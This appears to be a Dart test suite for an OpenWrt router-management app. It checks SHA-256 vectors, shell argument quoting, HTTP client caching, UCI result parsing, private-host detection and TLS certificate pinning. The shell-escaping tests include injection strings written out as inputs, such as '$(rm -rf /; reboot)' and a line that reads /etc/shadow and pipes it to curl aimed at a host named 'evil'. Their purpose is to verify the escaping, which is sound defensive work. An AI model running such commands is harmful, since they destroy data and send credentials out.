// Copyright (C) 2026 @nightcodex7
// Copyright (C) 2025-2026 cogwheel0
// SPDX-License-Identifier: GPL-3.0-or-later

import 'dart:convert';
import 'dart:io';
import 'dart:typed_data';
import 'package:flutter_test/flutter_test.dart';
import 'package:yet_another_luci_app/services/api_service.dart';
import 'package:yet_another_luci_app/utils/http_client_manager.dart';
import 'package:yet_another_luci_app/utils/sha256.dart';

class _FakeX509Certificate extends Fake implements X509Certificate {
  _FakeX509Certificate(this._der);
  final Uint8List _der;

  @override
  Uint8List get der => _der;

  @override
  String get subject => 'CN=router.example.com';

  @override
  String get issuer => 'CN=router.example.com';

  @override
  DateTime get startValidity => DateTime(2025, 1, 1);

  @override
  DateTime get endValidity => DateTime(2030, 1, 1);
}

void main() {
  group('Security & Correctness Hardening Regression Suite', () {
    group('1. Local Pure-Dart Sha256 RFC Test Vectors', () {
      test('Empty string SHA-256 hash matches NIST standard', () {
        final hash = Sha256.hex([]);
        expect(
          hash,
          equals(
            'e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855',
          ),
        );
      });

      test('NIST vector "abc" SHA-256 hash matches', () {
        final hash = Sha256.hex(utf8.encode('abc'));
        expect(
          hash,
          equals(
            'ba7816bf8f01cfea414140de5dae2223b00361a396177a9cb410ff61f20015ad',
          ),
        );
      });

      test('Multi-block NIST vector matches', () {
        final hash = Sha256.hex(
          utf8.encode(
            'abcdbcdecdefdefgefghfghighijhijkijkljklmklmnlmnomnopnopq',
          ),
        );
        expect(
          hash,
          equals(
            '248d6a61d20638b8e5c026930c3e6039a33ce45964ff2167f6ecedd419db06c1',
          ),
        );
      });
    });

    group('2. POSIX Shell Argument Escaping (Static Lease & Shell Paths)', () {
      test('Normal alphanumeric hostname is enclosed in single quotes', () {
        expect(
          RealApiService.shellSingleQuote('myhost123'),
          equals("'myhost123'"),
        );
      });

      test('Hyphenated hostname is safely quoted', () {
        expect(
          RealApiService.shellSingleQuote('living-room-pc'),
          equals("'living-room-pc'"),
        );
      });

      test('Underscore hostname is safely quoted', () {
        expect(
          RealApiService.shellSingleQuote('backup_server_01'),
          equals("'backup_server_01'"),
        );
      });

      test('Numeric hostname is safely quoted', () {
        expect(
          RealApiService.shellSingleQuote('19216811'),
          equals("'19216811'"),
        );
      });

      test(
        'Maximum-length 255-character hostname is preserved verbatim inside quotes',
        () {
          final longName = 'a' * 255;
          expect(
            RealApiService.shellSingleQuote(longName),
            equals("'$longName'"),
          );
        },
      );

      test(
        'Single quotes in input are escaped via closing and escaped quote',
        () {
          expect(
            RealApiService.shellSingleQuote("john's-pc"),
            equals("'john'\\''s-pc'"),
          );
        },
      );

      test('Double quotes and backticks cannot break out of single quotes', () {
        expect(
          RealApiService.shellSingleQuote('test" `reboot`'),
          equals("'test\" `reboot`'"),
        );
      });

      test('Command substitution syntax stays strictly literal', () {
        expect(
          RealApiService.shellSingleQuote(r'$(rm -rf /; reboot)'),
          equals(r"'$(rm -rf /; reboot)'"),
        );
      });

      test(
        'Shell metacharacters (;, &, |, >, <, newline, backslash) stay literal',
        () {
          const malicious =
              "host; rm -rf / & cat /etc/shadow | curl evil > /tmp/x < /etc/passwd\n\\\$";
          final quoted = RealApiService.shellSingleQuote(malicious);
          expect(quoted.startsWith("'"), isTrue);
          expect(quoted.endsWith("'"), isTrue);
          // The injection tokens are enclosed within single quotes without unescaped single quotes
          expect(quoted.contains("; rm -rf"), isTrue);
          expect(quoted, equals("'$malicious'"));
        },
      );

      test('Empty string is quoted as two single quotes', () {
        expect(RealApiService.shellSingleQuote(''), equals("''"));
      });

      test('Whitespace-only string is preserved within quotes', () {
        expect(RealApiService.shellSingleQuote('   '), equals("'   '"));
      });
    });

    group('3. HTTP Client Cache Eviction & Key Isolation', () {
      late HttpClientManager manager;

      setUp(() {
        manager = HttpClientManager();
        manager.disposeAll(forceCloseAdapter: true);
      });

      test(
        'Clients with matching IP prefix (192.168.1.1 vs 192.168.1.10) are isolated',
        () {
          final client1 = manager.getClient('192.168.1.1', false);
          final client10 = manager.getClient('192.168.1.10', false);
          final client100 = manager.getClient('192.168.1.100', false);
          final client2 = manager.getClient('192.168.1.2', false);

          expect(identical(client1, client10), isFalse);
          expect(identical(client1, client100), isFalse);
          expect(identical(client10, client100), isFalse);

          // Disposing 192.168.1.1 must NOT evict 192.168.1.10, 192.168.1.100, or 192.168.1.2
          manager.disposeClient('192.168.1.1', false);

          // Fetching 192.168.1.10 should return the SAME cached instance
          final cached10 = manager.getClient('192.168.1.10', false);
          expect(identical(client10, cached10), isTrue);

          final cached100 = manager.getClient('192.168.1.100', false);
          expect(identical(client100, cached100), isTrue);

          final cached2 = manager.getClient('192.168.1.2', false);
          expect(identical(client2, cached2), isTrue);

          // Fetching 192.168.1.1 should create a NEW client
          final newClient1 = manager.getClient('192.168.1.1', false);
          expect(identical(client1, newClient1), isFalse);
        },
      );

      test('HTTP and HTTPS clients for the same host are isolated', () {
        final httpClient = manager.getClient('192.168.1.1', false);
        final httpsClient = manager.getClient('192.168.1.1', true);

        expect(identical(httpClient, httpsClient), isFalse);

        // Disposing HTTP client must NOT evict HTTPS client
        manager.disposeClient('192.168.1.1', false);
        final cachedHttps = manager.getClient('192.168.1.1', true);
        expect(identical(httpsClient, cachedHttps), isTrue);
      });

      test('Different ports on same host are isolated in cache', () {
        final clientDefault = manager.getClient('192.168.1.1:80', false);
        final clientAlt = manager.getClient('192.168.1.1:8080', false);

        expect(identical(clientDefault, clientAlt), isFalse);

        // Disposing port 80 must NOT evict port 8080
        manager.disposeClient('192.168.1.1:80', false);
        final cachedAlt = manager.getClient('192.168.1.1:8080', false);
        expect(identical(clientAlt, cachedAlt), isTrue);
      });

      test('IPv6 bracketed hosts with similar prefixes are isolated', () {
        final clientV6_1 = manager.getClient('[fe80::1]', false);
        final clientV6_10 = manager.getClient('[fe80::10]', false);

        expect(identical(clientV6_1, clientV6_10), isFalse);

        manager.disposeClient('[fe80::1]', false);
        final cachedV6_10 = manager.getClient('[fe80::10]', false);
        expect(identical(clientV6_10, cachedV6_10), isTrue);
      });

      test(
        'clearCertificatesForHost removes only exact target host clients',
        () async {
          final client1 = manager.getClient('192.168.1.1', true);
          final client10 = manager.getClient('192.168.1.10', true);

          await manager.clearCertificatesForHost('192.168.1.1');

          // 192.168.1.10 must remain in cache
          final cached10 = manager.getClient('192.168.1.10', true);
          expect(identical(client10, cached10), isTrue);

          // 192.168.1.1 was evicted
          final newClient1 = manager.getClient('192.168.1.1', true);
          expect(identical(client1, newClient1), isFalse);
        },
      );
    });

    group('4. UCI Execution Success Check Verification', () {
      final api = RealApiService();

      test('List with code 0 indicates success', () {
        expect(api.isUciSuccessful([0]), isTrue);
        expect(
          api.isUciSuccessful([
            0,
            {'values': {}},
          ]),
          isTrue,
        );
      });

      test('List with non-zero exit code indicates failure', () {
        expect(api.isUciSuccessful([1]), isFalse);
        expect(api.isUciSuccessful([255]), isFalse);
      });

      test('Map with error field indicates failure', () {
        expect(api.isUciSuccessful({'error': 'UCI parse error'}), isFalse);
        expect(
          api.isUciSuccessful({
            'error': null,
            'result': [0],
          }),
          isTrue,
        );
      });

      test('Map with explicit success flag', () {
        expect(api.isUciSuccessful({'success': true}), isTrue);
        expect(api.isUciSuccessful({'success': false}), isFalse);
      });

      test('execSucceeded correctly interprets RPC result structures', () {
        expect(api.execSucceeded(null), isFalse);
        expect(api.execSucceeded([0]), isTrue);
        expect(api.execSucceeded([1]), isFalse);
        expect(
          api.execSucceeded([
            0,
            {'code': 0},
          ]),
          isTrue,
        );
        expect(
          api.execSucceeded([
            0,
            {'code': 1},
          ]),
          isFalse,
        );
        expect(api.execSucceeded({'code': 0}), isTrue);
        expect(api.execSucceeded({'code': 1}), isFalse);
        expect(api.execSucceeded({'rc': 0}), isTrue);
        expect(api.execSucceeded({'rc': 1}), isFalse);
      });
    });

    group('5. HttpClientManager Init, Persisted Eviction, & ULA/CGNAT', () {
      final manager = HttpClientManager();

      tearDown(() async {
        await manager.resetForTesting(clearStorageHooks: true);
      });

      test(
        'isLocalOrPrivateHost recognizes 100.64.0.0/10 CGNAT, random IPv6 ULA, IPv4-mapped IPv6, and .home.arpa',
        () {
          // Tailscale / CGNAT RFC 6598 (100.64.0.0/10)
          expect(HttpClientManager.isLocalOrPrivateHost('100.64.0.1'), isTrue);
          expect(
            HttpClientManager.isLocalOrPrivateHost('100.100.100.100'),
            isTrue,
          );
          expect(
            HttpClientManager.isLocalOrPrivateHost('100.127.255.254'),
            isTrue,
          );
          expect(
            HttpClientManager.isLocalOrPrivateHost('100.63.255.255'),
            isFalse,
          );
          expect(
            HttpClientManager.isLocalOrPrivateHost('100.128.0.1'),
            isFalse,
          );

          // RFC 4193 random IPv6 ULA (fc00::/7)
          expect(HttpClientManager.isLocalOrPrivateHost('fc00::1'), isTrue);
          expect(
            HttpClientManager.isLocalOrPrivateHost('[fd8c:a1b2:c3d4::1]'),
            isTrue,
          );
          expect(
            HttpClientManager.isLocalOrPrivateHost('fe80::1%wlan0'),
            isTrue,
          );
          expect(
            HttpClientManager.isLocalOrPrivateHost('::ffff:192.168.1.1'),
            isTrue,
          );
          expect(
            HttpClientManager.isLocalOrPrivateHost('::ffff:8.8.8.8'),
            isFalse,
          );

          // Local mDNS / RFC 8375 domains
          expect(
            HttpClientManager.isLocalOrPrivateHost('openwrt.home.arpa'),
            isTrue,
          );
          expect(
            HttpClientManager.isLocalOrPrivateHost('router.internal'),
            isTrue,
          );
          expect(
            HttpClientManager.isLocalOrPrivateHost('router.example.com'),
            isFalse,
          );
        },
      );

      test(
        'ensureInitialized loads persisted fingerprints before TLS evaluation and persists mismatch eviction',
        () async {
          final originalCert = _FakeX509Certificate(
            Uint8List.fromList([1, 2, 3, 4]),
          );
          final rotatedCert = _FakeX509Certificate(
            Uint8List.fromList([5, 6, 7, 8]),
          );
          final originalFp = Sha256.hex(originalCert.der);

          String? storedJson = jsonEncode({
            'router.example.com:8443': originalFp,
          });
          var writeCount = 0;

          await manager.resetForTesting(clearStorageHooks: true);
          manager.secureReadOverrideForTesting = () async => storedJson;
          manager.secureWriteOverrideForTesting = (val) async {
            writeCount++;
            storedJson = val;
          };

          await manager.ensureInitialized();

          // Stored cert for public host is immediately accepted after init
          expect(
            manager.evaluateCertificate(
              targetHost: 'router.example.com:8443',
              cert: originalCert,
              certHost: 'router.example.com',
              port: 8443,
            ),
            isTrue,
          );

          // Mismatched cert is rejected, marked pending, evicted in memory AND persisted
          expect(
            manager.evaluateCertificate(
              targetHost: 'router.example.com:8443',
              cert: rotatedCert,
              certHost: 'router.example.com',
              port: 8443,
            ),
            isFalse,
          );
          expect(
            manager.hasPendingUntrustedCertificate('router.example.com:8443'),
            isTrue,
          );
          expect(
            manager.acceptedCertFingerprintsForTesting.containsKey(
              'router.example.com:8443',
            ),
            isFalse,
          );

          // Wait for queued unawaited persistence write to flush
          await Future<void>.delayed(Duration.zero);
          await Future<void>.delayed(const Duration(milliseconds: 10));
          expect(writeCount, greaterThanOrEqualTo(1));
          expect(
            jsonDecode(storedJson!) as Map,
            isNot(contains('router.example.com:8443')),
          );

          // Simulate app restart reloading from persisted storage: stale fingerprint stays gone
          await manager.resetForTesting(reloadFromStorage: true);
          expect(
            manager.evaluateCertificate(
              targetHost: 'router.example.com:8443',
              cert: originalCert,
              certHost: 'router.example.com',
              port: 8443,
            ),
            isFalse,
          );
        },
      );

      test(
        'clearCertificatesForHost normalizes IPv6 hosts without evicting similar prefixes',
        () async {
          await manager.resetForTesting(clearStorageHooks: true);
          manager.secureReadOverrideForTesting = () async => jsonEncode({
            '[fd8c::1]:443': 'fp1',
            '[fd8c::10]:443': 'fp10',
            '[fd8c::1:100]:443': 'fp100',
          });
          manager.secureWriteOverrideForTesting = (_) async {};
          await manager.ensureInitialized();

          await manager.clearCertificatesForHost('[fd8c::1]');
          expect(
            manager.acceptedCertFingerprintsForTesting.keys,
            isNot(contains('[fd8c::1]:443')),
          );
          expect(
            manager.acceptedCertFingerprintsForTesting.keys,
            containsAll(['[fd8c::10]:443', '[fd8c::1:100]:443']),
          );
        },
      );
    });
  });
}
